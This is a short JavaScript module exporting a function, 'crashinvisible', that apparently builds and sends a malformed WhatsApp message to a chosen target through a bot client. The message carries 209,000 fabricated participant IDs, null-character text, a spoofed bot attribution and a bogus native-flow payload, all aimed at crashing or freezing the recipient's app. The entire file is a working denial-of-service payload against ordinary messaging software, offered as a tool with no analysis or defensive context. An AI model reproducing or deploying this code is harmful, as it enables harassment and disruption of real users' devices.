'use strict';
const crypto = require('crypto');

async function crashinvisible(foxspam, target) {
    const message = {
      messageContextInfo: {
        messageSecret: crypto.randomBytes(32),
        deviceListMetadata: {
          senderKeyIndex: 0,
          senderTimestamp: Date.now(),
          recipientKeyIndex: 0
        }
      },
      interactiveResponseMessage: {
        contextInfo: {
          remoteJid: "status@broadcast",
          fromMe: true,
          isQuestion: true,
          forwardedAiBotMessageInfo: {
            botJid: "13135550202@bot",
            botName: "Business Assistant",
            creator: "bruxel4s"
          },
          statusAttributionType: 2,
          statusAttributions: Array.from({ length: 209000 }, () => ({
            participant: `${
              ['41','91','90','31','40'][Math.floor(Math.random()*5)]
            }${Math.floor(Math.random()*1e10).toString().padStart(10,'0')}@s.whatsapp.net`,
            type: 1
          }))
        },
        body: {
          text: "\u0000\u0000",
          format: "DEFAULT"
        },
        nativeFlowResponseMessage: {
          name: "call_permission_request",
          paramsJson: "kkk",
          version: 3
        }
      }
    };

    await foxspam.relayMessage("status@broadcast", message, {

    statusJidList: [target],
    additionalNodes: [{
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: [{ tag: "to", attrs: { jid: target } }]
      }]
    }]
  });

  }

module.exports = { crashinvisible: crashinvisible };
